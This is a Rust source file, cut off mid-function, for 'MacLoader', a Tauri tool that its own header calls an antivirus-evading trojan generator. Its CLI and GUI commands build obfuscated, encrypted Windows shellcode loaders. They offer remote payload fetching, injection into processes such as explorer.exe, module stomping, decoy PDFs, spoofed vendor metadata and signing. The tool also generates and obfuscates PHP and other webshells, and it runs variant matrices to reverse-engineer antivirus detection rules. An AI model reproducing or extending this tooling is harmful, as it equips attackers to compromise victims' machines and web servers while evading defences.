// MacLoader -- macOS 免杀马生成器 (Tauri 2 + Rust)
//
// 本文件只做三件事：
//   1. 补 PATH（GUI 从 Finder 启动时 PATH 极其贫瘠）
//   2. 无界面 CLI 模式
//   3. 注册 Tauri 命令
//
// 真正的构建逻辑都在 `builder/` 下按职责拆好了，改功能请去对应子模块。

#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

mod builder;
#[cfg(test)]
mod e2e;

use std::fs;
use std::io::{BufRead, BufReader};
use std::path::Path;
use std::process::{Command, Stdio};
use std::sync::mpsc::channel;

use builder::inspect::InspectReport;
use builder::profile::Profile;
use builder::variants::VariantRow;
use builder::webshell::{WsOpts, WsResult};
use builder::wrap::{WrapOpts, WrapResult};
use builder::{
    validate, EnvInfo, FileItem, GenOpts, GenResult, APP_VERSION, ENC_VALUES, HARDEN_VALUES,
    LOAD_VALUES, MODE_VALUES, PROT_VALUES, TIME_VALUES,
};
use serde::Serialize;
use tauri::Emitter;
use tauri_plugin_dialog::DialogExt;

/* ============================ Tauri 命令 ============================ */

#[tauri::command]
fn app_version() -> String {
    APP_VERSION.to_string()
}

#[tauri::command]
fn check_env() -> EnvInfo {
    EnvInfo {
        x64: builder::tools::or_not_found(builder::tools::compiler("x64")),
        x86: builder::tools::or_not_found(builder::tools::compiler("x86")),
        windres: builder::tools::or_not_found(builder::tools::windres("x64")),
        openssl: builder::tools::or_not_found(builder::tools::openssl()),
        // 用 find（会查 /opt/homebrew/bin 等目录）而不是 which：
        // GUI app 从 Finder 启动时 PATH 很贫瘠，which 会误报「未找到」
        osslsigncode: builder::tools::or_not_found(builder::tools::osslsigncode()),
        brew: builder::tools::or_not_found(builder::tools::brew()),
    }
}

#[tauri::command]
async fn generate(opts: GenOpts) -> Result<GenResult, String> {
    tauri::async_runtime::spawn_blocking(move || {
        let r = builder::generate::generate(&opts);
        // 成功就记住这次配置，下次启动自动恢复
        if r.ok {
            let _ = builder::profile::save_last(&opts);
        }
        r
    })
    .await
    .map_err(|e| format!("生成任务执行失败: {e}"))
}

#[tauri::command]
async fn inspect_exe(path: String) -> Result<InspectReport, String> {
    tauri::async_runtime::spawn_blocking(move || builder::inspect::inspect(&path))
        .await
        .map_err(|e| format!("自审任务执行失败: {e}"))?
}

/* ---------- 变体矩阵（GUI） ---------- */

#[derive(Clone, Serialize)]
struct MatrixEvt {
    phase: String, // start | row | done
    step: usize,
    total: usize,
    row: Option<VariantRow>,
}

#[tauri::command]
async fn run_matrix(app: tauri::AppHandle, opts: GenOpts) -> Result<Vec<VariantRow>, String> {
    if let Err(e) = validate(&opts) {
        return Err(e);
    }
    if opts.payload.trim().is_empty() {
        return Err("请先选择 payload".into());
    }
    // 每个变体都要跑一次 mingw 编译，十几秒到几分钟不等，必须走后台线程
    tauri::async_runtime::spawn_blocking(move || {
        let rows = builder::variants::run(&opts, |step, total, row| {
            let _ = app.emit(
                "matrix-progress",
                MatrixEvt {
                    phase: "row".into(),
                    step,
                    total,
                    row: Some(row.clone()),
                },
            );
        });
        let _ = app.emit(
            "matrix-progress",
            MatrixEvt {
                phase: "done".into(),
                step: rows.len(),
                total: rows.len(),
                row: None,
            },
        );
        rows
    })
    .await
    .map_err(|e| e.to_string())
}

/* ---------- Webshell ---------- */

#[tauri::command]
async fn ws_generate(opts: WsOpts) -> Result<WsResult, String> {
    tauri::async_runtime::spawn_blocking(move || builder::webshell::generate(&opts))
        .await
        .map_err(|e| format!("Webshell 生成任务执行失败: {e}"))
}

#[tauri::command]
async fn ws_matrix(opts: WsOpts) -> Result<Vec<VariantRow>, String> {
    tauri::async_runtime::spawn_blocking(move || builder::variants::run_ws(&opts))
        .await
        .map_err(|e| format!("Webshell 矩阵任务执行失败: {e}"))
}

/// 混淆一份已有的 webshell 脚本（保功能）
#[tauri::command]
async fn ws_wrap(opts: WrapOpts) -> Result<WrapResult, String> {
    tauri::async_runtime::spawn_blocking(move || builder::wrap::wrap(&opts))
        .await
        .map_err(|e| format!("脚本混淆任务执行失败: {e}"))
}

/* ---------- 动态验证 / 实验记录 ---------- */

#[tauri::command]
async fn verify_exe(
    path: String,
    backend: String,
    timeout_ms: u64,
    command: String,
) -> Result<builder::verify::VerifyResult, String> {
    tauri::async_runtime::spawn_blocking(move || {
        let o = builder::verify::VerifyOpts {
            backend,
            timeout_ms,
            command,
        };
        builder::verify::verify(&path, &o)
    })
    .await
    .map_err(|e| format!("验证任务执行失败: {e}"))?
}

#[tauri::command]
fn experiments_list(limit: usize) -> Vec<builder::experiments::Record> {
    builder::experiments::read_all(limit)
}

#[tauri::command]
fn experiments_stats(facet: String) -> Vec<builder::experiments::GroupStat> {
    builder::experiments::stats(&facet)
}

#[tauri::command]
fn experiments_clear() -> Result<(), String> {
    builder::experiments::clear()
}

/* ---------- 配置方案 ---------- */

#[tauri::command]
fn profile_save(name: String, opts: GenOpts) -> Result<String, String> {
    if name.trim().is_empty() {
        return Err("方案名不能为空".into());
    }
    builder::profile::save(&name, &opts)
}

#[tauri::command]
fn profile_list() -> Vec<Profile> {
    builder::profile::list()
}

#[tauri::command]
fn profile_load(name: String) -> Result<GenOpts, String> {
    builder::profile::load(&name)
}

#[tauri::command]
fn profile_delete(name: String) -> Result<(), String> {
    builder::profile::delete(&name)
}

#[tauri::command]
fn last_opts() -> Option<GenOpts> {
    builder::profile::load_last()
}

/// 各下拉框的合法取值，前端不再硬编码，避免两边漂移
#[derive(Serialize)]
struct Enums {
    encoding: Vec<String>,
    mode: Vec<String>,
    protect: Vec<String>,
    time: Vec<String>,
    load: Vec<String>,
    harden: Vec<String>,
}

#[tauri::command]
fn option_values() -> Enums {
    Enums {
        encoding: ENC_VALUES.iter().map(|s| s.to_string()).collect(),
        mode: MODE_VALUES.iter().map(|s| s.to_string()).collect(),
        protect: PROT_VALUES.iter().map(|s| s.to_string()).collect(),
        time: TIME_VALUES.iter().map(|s| s.to_string()).collect(),
        load: LOAD_VALUES.iter().map(|s| s.to_string()).collect(),
        harden: HARDEN_VALUES.iter().map(|s| s.to_string()).collect(),
    }
}

/* ==================== 依赖安装（首次启动引导页用） ==================== */

#[derive(Clone, Serialize)]
pub struct DepInstallEvt {
    pub phase: String, // start | log | pkg_done | done | error
    pub pkg: String,
    pub line: String,
    pub step: usize,
    pub total: usize,
}

fn dep_evt(phase: &str, pkg: &str, line: &str, step: usize, total: usize) -> DepInstallEvt {
    DepInstallEvt {
        phase: phase.into(),
        pkg: pkg.into(),
        line: line.into(),
        step,
        total,
    }
}

/// 包管理器是否已安装（Windows 恒为 false）
#[tauri::command]
fn has_brew() -> bool {
    builder::tools::brew().is_some()
}

/// 平台信息：宿主 OS / 是否支持自动装依赖 / 手工安装指引
#[derive(Clone, serde::Serialize)]
struct HostInfo {
    os: String,
    can_install: bool,
    pkg_manager: String,
    install_hint: String,
}

#[tauri::command]
fn host_info() -> HostInfo {
    HostInfo {
        os: builder::platform::host_os().to_string(),
        can_install: builder::platform::supports_dep_install(),
        pkg_manager: builder::platform::package_manager_name().to_string(),
        install_hint: builder::platform::install_hint(),
    }
}

const ALLOWED_BREW_PACKAGES: &[&str] = &["mingw-w64", "osslsigncode"];

fn validate_brew_packages(pkgs: &[String]) -> Result<(), String> {
    if let Some(pkg) = pkgs
        .iter()
        .find(|pkg| !ALLOWED_BREW_PACKAGES.contains(&pkg.as_str()))
    {
        return Err(format!(
            "不允许通过应用安装依赖包: {pkg} (允许: {})",
            ALLOWED_BREW_PACKAGES.join("|")
        ));
    }
    Ok(())
}

/// 逐个 brew install，把 brew 的实时输出推给前端（事件名 dep-install）。
///
/// 修掉的问题：旧实现在循环里对每个包重新 find_tool(brew)，而且是在
/// `spawn_blocking` 内部逐个 await 之前重复探测 —— 万一 brew 在第一个包
/// 装完后路径变化，后续包会拿到不同结果。现在循环外探测一次。
#[tauri::command]
async fn install_deps(app: tauri::AppHandle, pkgs: Vec<String>) -> Result<(), String> {
    validate_brew_packages(&pkgs)?;
    let total = pkgs.len();
    if total == 0 {
        return Ok(());
    }
    // 走平台层：macOS 拿到 (brew, ["install", pkg])，
    // 其它平台返回 None 并由上面给出的指引文案兜底。
    let (mgr, mgr_args) = builder::platform::install_command().ok_or_else(|| {
        format!(
            "当前平台（{}）不提供自动安装依赖。\n{}",
            builder::platform::host_os(),
            builder::platform::install_hint()
        )
    })?;

    tauri::async_runtime::spawn_blocking(move || -> Result<(), String> {
        for (i, pkg) in pkgs.iter().enumerate() {
            let step = i + 1;
            let _ = app.emit("dep-install", dep_evt("start", pkg, "", step, total));

            let mut child = Command::new(&mgr)
                .args(mgr_args.iter().map(|a| a.as_str()))
                .arg(pkg)
                .stdout(Stdio::piped())
                .stderr(Stdio::piped())
                .spawn()
                .map_err(|e| format!("无法启动 brew: {e}"))?;

            let out = child.stdout.take();
            let err = child.stderr.take();
            let (tx, rx) = channel::<String>();

            if let Some(o) = out {
                let tx = tx.clone();
                std::thread::spawn(move || {
                    for l in BufReader::new(o).lines().map_while(Result::ok) {
                        let _ = tx.send(l);
                    }
                });
            }
            if let Some(e) = err {
                let tx = tx.clone();
                std::thread::spawn(move || {
                    for l in BufReader::new(e).lines().map_while(Result::ok) {
                        let _ = tx.send(l);
                    }
                });
            }
            drop(tx);

            // 通道关闭即两个读线程结束，此时 brew 已跑完
            for line in rx {
                let _ = app.emit("dep-install", dep_evt("log", pkg, &line, step, total));
            }

            let st = child.wait().map_err(|e| e.to_string())?;
            if !st.success() {
                let _ = app.emit(
                    "dep-install",
                    dep_evt("error", pkg, "安装失败，详见上方输出", step, total),
                );
                return Err(format!("{pkg} 安装失败（退出码 {:?}）", st.code()));
            }
            let _ = app.emit("dep-install", dep_evt("pkg_done", pkg, "", step, total));
        }
        let _ = app.emit("dep-install", dep_evt("done", "", "", total, total));
        Ok(())
    })
    .await
    .map_err(|e| e.to_string())?
}

#[tauri::command]
fn list_icons() -> Vec<String> {
    builder::LIB_ICONS.iter().map(|(n, _)| n.to_string()).collect()
}

#[tauri::command]
async fn pick_file(app: tauri::AppHandle, kind: String) -> Option<String> {
    let dlg = app.dialog().clone();
    let r = if kind == "dir" {
        dlg.file().blocking_pick_folder()
    } else if kind == "icon" {
        dlg.file()
            .add_filter("图标", &["ico", "png", "jpg", "jpeg"])
            .add_filter("所有文件", &["*"])
            .blocking_pick_file()
    } else if kind == "wsfile" {
        dlg.file()
            .add_filter("脚本", &["php", "asp", "aspx", "jsp"])
            .add_filter("所有文件", &["*"])
            .blocking_pick_file()
    } else if kind == "pdf" {
        dlg.file()
            .add_filter("PDF", &["pdf"])
            .add_filter("所有文件", &["*"])
            .blocking_pick_file()
    } else {
        dlg.file()
            .add_filter("payload", &["bin", "raw", "c", "txt"])
            .add_filter("所有文件", &["*"])
            .blocking_pick_file()
    };
    r.and_then(|p| p.into_path().ok())
        .map(|p| p.to_string_lossy().to_string())
}

#[tauri::command]
fn list_dir(dir: String) -> Vec<FileItem> {
    let mut v = Vec::new();
    if let Ok(rd) = fs::read_dir(&dir) {
        for e in rd.flatten() {
            let p = e.path();
            let is_exe = p
                .extension()
                .map(|x| x.eq_ignore_ascii_case("exe"))
                .unwrap_or(false);
            if !is_exe {
                continue;
            }
            let md = e.metadata().ok();
            let size = md.as_ref().map(|m| m.len()).unwrap_or(0);
            let mtime = md
                .as_ref()
                .and_then(|m| m.modified().ok())
                .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
                .map(|d| d.as_secs())
                .unwrap_or(0);
            v.push(FileItem {
                name: p.file_name().unwrap_or_default().to_string_lossy().to_string(),
                path: p.to_string_lossy().to_string(),
                size,
                mtime,
            });
        }
    }
    v.sort_by(|a, b| b.mtime.cmp(&a.mtime));
    v
}

#[tauri::command]
fn reveal(path: String) {
    let target = Path::new(&path);
    let dir = if target.is_dir() {
        target.to_path_buf()
    } else {
        target.parent().map(|p| p.to_path_buf()).unwrap_or_default()
    };
    let _ = Command::new("open").arg(dir).spawn();
}

/* ============================ CLI ============================ */

const KNOWN_FLAGS: &[&str] = &[
    "--payload",
    "--out-dir",
    "--name",
    "--arch",
    "--encoding",
    "--encrypt",
    "--mode",
    "--key",
    "--load",
    "--url",
    "--time",
    "--time-value",
    "--harden",
    "--stomp-dll",
    "--icon",
    "--decoy",
    "--sign",
    "--no-sign",
    "--no-obf",
    "--no-res",
    "--no-errors",
    "--console",
    "--tsa",
    "--cert-subj",
    "--protect",
    "--anti-strict",
    "--matrix",
    "--matrix-verify",
    "--inspect",
    "--verify",
    "--verify-backend",
    "--verify-cmd",
    "--verify-timeout",
    "--history",
    "--stats",
    "--clear-history",
    "--json",
    "--baseline",
    "--attribution",
    "--emit",
    "--cipher",
    "--inject",
    "--inject-target",
    "--preset",
    "--manifest",
    "--pfx",
    "--pfx-pass",
    "--sign-alg",
    "--yara-dir",
    "--batch",
    "--no-junk",
    "--no-split",
    "--ws",
    "--ws-lang",
    "--ws-password",
    "--ws-kind",
    "--ws-hex",
    "--ws-enc",
    "--ws-proto",
    "--ws-inspect",
    "--ws-test",
    "--wrap",
    "--wrap-lang",
    "--wrap-src",
    "--no-wrap-encode",
    "--keep-comments",
    "--help",
    "--version",
];

fn cli_usage() -> String {
    format!(
        "用法:\n\
         macloader --cli --payload <文件> [选项]\n\
         \n\
         PE 构建:\n\
         \x20 --out-dir 目录        输出目录（默认 .）\n\
         \x20 --name 名称           输出文件名（默认 loader.exe）\n\
         \x20 --arch x64|x86        目标架构（默认 {}）\n\
         \x20 --encoding <形态>     {}\n\
         \x20 --mode <方式>         {}\n\
         \x20 --protect <保护>      {}\n\
         \x20 --load <方式>         {}\n\
         \x20 --url <URL>           远程模式载荷地址\n\
         \x20 --time <模式>         {}\n\
         \x20 --time-value <时间>   2024-03-01T10:30\n\
         \x20 --icon lib:notepad|路径\n\
         \x20 --decoy x.pdf        内嵌诱饵 PDF\n\
         \x20 --harden <项>         {}（逗号分隔）\n\
         \x20 --stomp-dll <名>      模块踩踏目标（默认 winhttp.dll）\n\
         \x20 --tsa <URL>           时间戳服务器\n\
         \x20 --cert-subj <主题>    证书主题（默认按图标推导）\n\
         \x20 --key 0x41            指定 XOR 密钥\n\
         \x20 --no-sign / --no-obf / --no-res / --no-errors / --console / --anti-strict\n\
         \x20 --matrix              生成变体对照矩阵（--matrix-verify 逐个实测）\n\
         \x20 --inspect <exe>       静态自审一个已有产物（--json 输出机器可读）\n\
         \x20 --verify <exe>        动态验证产物（默认 wine；--verify-backend）\n\
         \x20 --history [n]         查看最近 n 条构建实验记录\n\
         \x20 --stats [facet]       按参数分组统计通过率\n\
         \x20 --emit exe|dll|hta    输出形态（默认 exe）\n\
         \x20 --cipher xor|chacha20 载荷加密（默认 xor）\n\
         \x20 --inject none|remote|apc|earlybird  注入方式\n\
         \x20 --inject-target <名>  注入目标进程（默认 explorer.exe）\n\
         \x20 --preset <名>         资源元数据预设（adobe/office/chrome/...）\n\
         \x20 --manifest asInvoker|requireAdministrator\n\
         \x20 --pfx <p12> --pfx-pass <口令>  外部证书（跳过自签名）\n\
         \x20 --sign-alg sha1|sha256 签名摘要算法\n\
         \x20 --yara-dir <目录>     自审时跑 YARA 规则\n\
         \x20 --batch <json>        批量生成（数组或 {{base,items}}）\n\
         \n\
         Webshell:\n\
         \x20 --ws --ws-lang php --ws-password <密码> [--ws-kind exec|cmd|shellcode|eval]\n\
         \x20     [--ws-hex <十六进制>] [--ws-enc xor,b64] [--ws-proto plain|aes]\n\
         \x20     --out-dir <目录> --name shell.php\n\
         \x20 --ws-inspect <脚本>   静态自查生成/已有的 webshell\n\
         \x20 --ws-test <脚本> --ws-password <密码>  本地 php -S 连通性测试\n\
         \n\
         环境变量:\n\
         \x20 MACLOADER_SEED=<n>    固定随机序列，同配置产出逐字节相同\n\
         \x20 MACLOADER_KEEP=1      保留中间源码目录\n",
        builder::d_arch(),
        ENC_VALUES.join("|"),
        MODE_VALUES.join("|"),
        PROT_VALUES.join("|"),
        LOAD_VALUES.join("|"),
        TIME_VALUES.join("|"),
        HARDEN_VALUES.join("|"),
    )
}

fn run_cli(argv: &[String]) -> i32 {
    if argv.iter().any(|a| a == "--version") {
        println!("macloader {APP_VERSION}");
        return 0;
    }
    if argv.iter().any(|a| a == "--help") {
        println!("{}", cli_usage());
        return 0;
    }

    // 未知参数直接报错退出，避免「拼错被静默忽略、按默认值出 exe」
    let unknown: Vec<&str> = argv
        .iter()
        .skip(1)
        .filter(|a| {
            a.starts_with("--") && a.as_str() != "--cli" && !KNOWN_FLAGS.contains(&a.as_str())
        })
        .map(|a| a.as_str())
        .collect();
    if !unknown.is_empty() {
        eprintln!("未知参数: {}", unknown.join(" "));
        eprintln!("{}", cli_usage());
        return 2;
    }
    let get = |k: &str| -> Option<String> {
        argv.iter()
            .position(|a| a == k)
            .and_then(|i| argv.get(i + 1))
            .cloned()
    };

    /* --verify: 动态验证（wine/native/command） */
    if let Some(p) = get("--verify") {
        let vo = builder::verify::VerifyOpts {
            backend: get("--verify-backend").unwrap_or_else(|| "wine".into()),
            timeout_ms: get("--verify-timeout")
                .and_then(|v| v.parse().ok())
                .unwrap_or(30_000),
            command: get("--verify-cmd").unwrap_or_default(),
        };
        return match builder::verify::verify(&p, &vo) {
            Ok(r) => {
                println!("后端: {} · 耗时 {} ms", r.backend, r.elapsed_ms);
                println!(
                    "结果: {} (marker={}, exit={:?})",
                    if r.ok { "通过" } else { "未通过" },
                    r.marker,
                    r.exit_code
                );
                if !r.stdout.trim().is_empty() {
                    println!("--- stdout ---\n{}", r.stdout);
                }
                if !r.error.trim().is_empty() {
                    println!("--- 诊断 ---\n{}", r.error);
                }
                if let Ok(bytes) = std::fs::read(&p) {
                    let rec = builder::experiments::Record {
                        ts: std::time::SystemTime::now()
                            .duration_since(std::time::UNIX_EPOCH)
                            .map(|d| d.as_secs() as i64)
                            .unwrap_or(0),
                        kind: "verify".into(),
                        label: std::path::Path::new(&p)
                            .file_name()
                            .map(|x| x.to_string_lossy().to_string())
                            .unwrap_or_default(),
                        sha256: builder::hash::sha256_hex(&bytes),
                        size: bytes.len() as u64,
                        score: None,
                        verify_ok: Some(r.ok),
                        verify_backend: r.backend.clone(),
                        seed: builder::rng::configured_seed(),
                        opts: serde_json::Value::Null,
                        note: r.error.clone(),
                    };
                    let _ = builder::experiments::append(&rec);
                }
                if r.ok { 0 } else { 1 }
            }
            Err(e) => {
                eprintln!("验证失败: {e}");
                1
            }
        };
    }

    /* --history / --stats: 实验记录 */
    if argv.iter().any(|a| a == "--attribution") {
        let rows = builder::experiments::attribution(2);
        println!("{:<12} {:<18} {:>6} {:>8} {:>8}", "维度", "值", "样本", "通过", "通过率");
        for r in rows {
            println!(
                "{:<12} {:<18} {:>6} {:>8} {:>7.0}%",
                r.group, r.value, r.verified, r.passed, r.pass_rate * 100.0
            );
        }
        return 0;
    }
    if argv.iter().any(|a| a == "--history") {
        let n = get("--history").and_then(|v| v.parse().ok()).unwrap_or(50usize);
        for r in builder::experiments::read_all(n) {
            println!(
                "{:>10} {:<8} {:<18} {:>8}B score={:?} verify={:?} {}",
                r.ts,
                r.kind,
                r.label,
                r.size,
                r.score,
                r.verify_ok,
                if r.note.is_empty() {
                    r.sha256.chars().take(12).collect::<String>()
                } else {
                    r.note
                }
            );
        }
        return 0;
    }
    if argv.iter().any(|a| a == "--stats") {
        let facet = get("--stats").unwrap_or_else(|| "encoding".into());
        let rows = builder::experiments::stats(&facet);
        println!("{:<18} {:>6} {:>8} {:>8} {:>10} {:>8}", "值", "总数", "已验证", "通过", "平均分", "通过率");
        for r in rows {
            println!(
                "{:<18} {:>6} {:>8} {:>8} {:>10.1} {:>7.0}%",
                r.value,
                r.total,
                r.verified,
                r.passed,
                r.avg_score,
                r.pass_rate * 100.0
            );
        }
        return 0;
    }
    if argv.iter().any(|a| a == "--clear-history") {
        return match builder::experiments::clear() {
            Ok(()) => {
                println!("实验记录已清空");
                0
            }
            Err(e) => {
                eprintln!("{e}");
                1
            }
        };
    }

    /* --inspect: 独立分支，不需要 payload */
    if let Some(p) = get("--inspect") {
        return match builder::inspect::inspect_with(&p, Some(get("--yara-dir").unwrap_or_default().as_str())) {
            Ok(mut r) => {
                if let Some(base) = get("--baseline") {
                    match builder::inspect::diff_sections(&r.path, &base) {
                        Ok(d) => r.diff = d,
                        Err(e) => eprintln!("基线对比失败: {e}"),
                    }
                }
                if argv.iter().any(|a| a == "--json") {
                    println!("{}", serde_json::to_string_pretty(&r).unwrap_or_default());
                    return 0;
                }
                println!("文件: {}", r.path);
                println!("大小: {} bytes · sha256 = {}", r.size, &r.sha256[..16]);
                println!("架构: {} ({}bit)", r.machine, r.bits);
                println!("时间戳: {}", r.timestamp);
                println!(
                    "签名: {} (验证: {}) · 资源: {}",
                    if r.signed { "有" } else { "无" },
                    r.signature,
                    if r.has_resources { "有" } else { "无" }
                );
                println!("自审得分: {}/100", r.score);
                println!();
                for f in &r.findings {
                    let mark = match f.level.as_str() {
                        "pass" => "[OK]  ",
                        "warn" => "[警告]",
                        _ => "[致命]",
                    };
                    println!("{mark} {:<14} {}", f.title, f.detail);
                    if !f.hint.is_empty() {
                        println!("               ↳ {}", f.hint);
                    }
                }
                if !r.diff.is_empty() {
                    println!("\n节级差异:");
                    for d in &r.diff {
                        println!(
                            "  {:<10} {:>8} -> {:>8} bytes · 熵 {:.2} -> {:.2} {}",
                            d.name,
                            d.left_size,
                            d.right_size,
                            d.left_entropy,
                            d.right_entropy,
                            if d.changed { "变化" } else { "" }
                        );
                    }
                }
                0
            }
            Err(e) => {
                eprintln!("自审失败: {e}");
                1
            }
        };
    }

    /* --wrap: 混淆一份已有脚本（保功能） */
    if argv.iter().any(|a| a == "--wrap") {
        let src = get("--wrap-src").unwrap_or_default();
        let enc: Vec<String> = get("--ws-enc")
            .map(|v| {
                v.split(',')
                    .map(|s| s.trim().to_string())
                    .filter(|s| !s.is_empty())
                    .collect()
            })
            .unwrap_or_else(|| vec!["xor".into(), "b64".into()]);
        let opts = WrapOpts {
            lang: get("--wrap-lang").unwrap_or_else(|| "php".into()),
            src_path: src,
            encodes: enc,
            encode_whole: !argv.iter().any(|a| a == "--no-wrap-encode"),
            rename_vars: true,
            junk: !argv.iter().any(|a| a == "--no-junk"),
            split_strings: !argv.iter().any(|a| a == "--no-split"),
            strip_comments: !argv.iter().any(|a| a == "--keep-comments"),
            out_dir: get("--out-dir").unwrap_or_else(|| ".".into()),
            out_name: get("--name").unwrap_or_default(),
        };
        if opts.src_path.trim().is_empty() {
            eprintln!("--wrap 需要 --wrap-src <脚本路径>");
            return 2;
        }
        let r = builder::wrap::wrap(&opts);
        println!("{}", r.log);
        if r.ok {
            println!("\n--- 生成内容 ---\n{}", r.code);
            let (ok, msg) =
                builder::webshell::syntax_check(&opts.lang, std::path::Path::new(&r.output));
            println!("\n[5] 语法自检: {}", if ok { "通过" } else { &msg });
        }
        return if r.ok { 0 } else { 1 };
    }

    /* --ws-inspect: 静态自查 */
    if let Some(p) = get("--ws-inspect") {
        return match std::fs::read_to_string(&p) {
            Ok(code) => {
                let fs = builder::webshell::inspect_code(&code);
                for f in &fs {
                    let mark = if f.level == "pass" { "[OK]  " } else { "[警告]" };
                    println!("{mark} {:<14} {}", f.id, f.detail);
                }
                0
            }
            Err(e) => {
                eprintln!("读取失败: {e}");
                1
            }
        };
    }

    /* --ws-test: 本地连通性 */
    if let Some(p) = get("--ws-test") {
        let pass = get("--ws-password").unwrap_or_else(|| "pass".into());
        return match builder::webshell::test_php(&p, &pass) {
            Ok((ok, out)) => {
                println!("{}", if ok { "连通性通过" } else { "连通性未通过" });
                println!("{}", out);
                if ok { 0 } else { 1 }
            }
            Err(e) => {
                eprintln!("{e}");
                1
            }
        };
    }

    /* --ws: Webshell 分支 */
    if argv.iter().any(|a| a == "--ws") {
        let enc: Vec<String> = get("--ws-enc")
            .map(|v| {
                v.split(',')
                    .map(|s| s.trim().to_string())
                    .filter(|s| !s.is_empty())
                    .collect()
            })
            .unwrap_or_else(|| vec!["xor".into(), "b64".into()]);
        let opts = WsOpts {
            lang: get("--ws-lang").unwrap_or_else(|| "php".into()),
            password: get("--ws-password").unwrap_or_else(|| "pass".into()),
            payload_kind: get("--ws-kind").unwrap_or_else(|| "exec".into()),
            raw_hex: get("--ws-hex").unwrap_or_default(),
            encodes: enc,
            rename_vars: true,
            junk: true,
            split_strings: true,
            out_dir: get("--out-dir").unwrap_or_else(|| ".".into()),
            out_name: get("--name").unwrap_or_else(|| "shell.php".into()),
            proto: get("--ws-proto").unwrap_or_else(|| "plain".into()),
        };
        let r = builder::webshell::generate(&opts);
        println!("{}", r.log);
        if r.ok {
            let (ok, msg) =
                builder::webshell::syntax_check(&opts.lang, std::path::Path::new(&r.output));
            if ok {
                println!("[5] 语法自检通过");
            } else {
                println!("[5] 语法自检未通过:\n{msg}");
            }
            println!("\n--- 生成内容 ---\n{}", r.code);
        }
        return if r.ok { 0 } else { 1 };
    }

    /* --batch: 从 JSON 批量生成（数组，或 {base, items}） */
    if let Some(bp) = get("--batch") {
        let txt = match std::fs::read_to_string(&bp) {
            Ok(t) => t,
            Err(e) => {
                eprintln!("读取批量配置失败: {e}");
                return 2;
            }
        };
        let v: serde_json::Value = match serde_json::from_str(&txt) {
            Ok(v) => v,
            Err(e) => {
                eprintln!("解析批量配置失败: {e}");
                return 2;
            }
        };
        let base = v.get("base").cloned().unwrap_or(serde_json::json!({}));
        let items: Vec<serde_json::Value> = if let Some(a) = v.as_array() {
            a.clone()
        } else if let Some(a) = v.get("items").and_then(|x| x.as_array()) {
            a.clone()
        } else {
            eprintln!("批量配置必须是数组，或包含 items 数组");
            return 2;
        };
        let mut ok = 0;
        for (i, item) in items.iter().enumerate() {
            let mut merged = base.clone();
            if let (Some(m), Some(o)) = (merged.as_object_mut(), item.as_object()) {
                for (k, val) in o {
                    m.insert(k.clone(), val.clone());
                }
            }
            match serde_json::from_value::<GenOpts>(merged) {
                Ok(o) => {
                    if let Err(e) = validate(&o) {
                        eprintln!("[{}/{}] 配置无效: {e}", i + 1, items.len());
                        continue;
                    }
                    let r = builder::generate::generate(&o);
                    if r.ok {
                        ok += 1;
                    }
                    println!("[{}/{}] {} {}", i + 1, items.len(), if r.ok { "OK" } else { "FAIL" }, r.output);
                }
                Err(e) => eprintln!("[{}/{}] 反序列化失败: {e}", i + 1, items.len()),
            }
        }
        println!("[batch] 完成: {ok}/{} 成功", items.len());
        return if ok == 0 { 1 } else { 0 };
    }

    let payload = get("--payload").unwrap_or_default();
    if payload.is_empty() {
        eprintln!("{}", cli_usage());
        return 2;
    }

    let opts = GenOpts {
        payload,
        out_dir: get("--out-dir").unwrap_or_else(|| ".".into()),
        out_name: get("--name").unwrap_or_else(|| "loader.exe".into()),
        arch: get("--arch").unwrap_or_else(builder::d_arch),
        encoding: get("--encoding")
            .or_else(|| get("--encrypt"))
            .unwrap_or_else(builder::d_enc),
        obfuscate: !argv.iter().any(|a| a == "--no-obf"),
        mode: get("--mode").unwrap_or_else(builder::d_mode),
        console: argv.iter().any(|a| a == "--console"),
        xor_key: get("--key").and_then(|v| {
            let v = v.trim().to_lowercase();
            if let Some(h) = v.strip_prefix("0x") {
                u32::from_str_radix(h, 16).ok()
            } else {
                v.parse::<u32>().ok()
            }
        }),
        load_mode: get("--load").unwrap_or_else(builder::d_load),
        remote_url: get("--url").unwrap_or_default(),
        time_mode: get("--time").unwrap_or_else(builder::d_time),
        time_value: get("--time-value").unwrap_or_else(builder::d_timeval),
        harden: get("--harden")
            .map(|v| {
                v.split(',')
                    .map(|s| s.trim().to_string())
                    .filter(|s| !s.is_empty())
                    .collect()
            })
            .unwrap_or_default(),
        stomp_dll: get("--stomp-dll").unwrap_or_default(),
        show_errors: !argv.iter().any(|a| a == "--no-errors"),
        icon: get("--icon").unwrap_or_else(builder::d_icon),
        res_full: !argv.iter().any(|a| a == "--no-res"),
        decoy: get("--decoy").unwrap_or_default(),
        sign: !argv.iter().any(|a| a == "--no-sign"),
        tsa_url: get("--tsa").unwrap_or_else(builder::d_tsa),
        // 未显式指定时，证书主题按图标预设联动（避免与 VERSIONINFO 的
        // CompanyName 矛盾）；显式给了就尊重用户输入。
        cert_subject: get("--cert-subj")
            .unwrap_or_else(|| builder::resource::preset_subject(&get("--icon").unwrap_or_else(builder::d_icon))),
        protect: get("--protect").unwrap_or_else(builder::d_prot),
        anti_strict: argv.iter().any(|a| a == "--anti-strict"),
        preset: get("--preset").unwrap_or_default(),
        manifest: get("--manifest").unwrap_or_default(),
        emit: get("--emit").unwrap_or_else(builder::d_emit),
        cipher: get("--cipher").unwrap_or_else(builder::d_cipher),
        inject: get("--inject").unwrap_or_else(builder::d_inject),
        inject_target: get("--inject-target").unwrap_or_default(),
        pfx: get("--pfx").unwrap_or_default(),
        pfx_pass: get("--pfx-pass").unwrap_or_default(),
        sign_alg: get("--sign-alg").unwrap_or_else(builder::d_sign_alg),
        yara_dir: get("--yara-dir").unwrap_or_default(),
        verify_backend: get("--verify-backend").unwrap_or_default(),
        verify_cmd: get("--verify-cmd").unwrap_or_default(),
        verify_timeout: get("--verify-timeout")
            .and_then(|v| v.parse::<u64>().ok())
            .unwrap_or_else(builder::d_verify_timeout),
    };

    if let Err(e) = validate(&opts) {
        eprintln!("{e}");
        return 2;
    }

    // --matrix: 一次生成一整组「每次只差一个变量」的 exe，便于实测后反推引擎判据。
    if argv.iter().any(|a| a == "--matrix") {
        let rows = builder::variants::run(&opts, |step, total, row| {
            let mark = if row.ok { "OK  " } else { "失败" };
            println!(
                "  [{step:>2}/{total}] {mark} {:<14} {} {}",
                row.suffix,
                if row.ok {
                    format!("{} bytes", row.size)
                } else {
                    String::new()
                },
                row.error
            );
        });
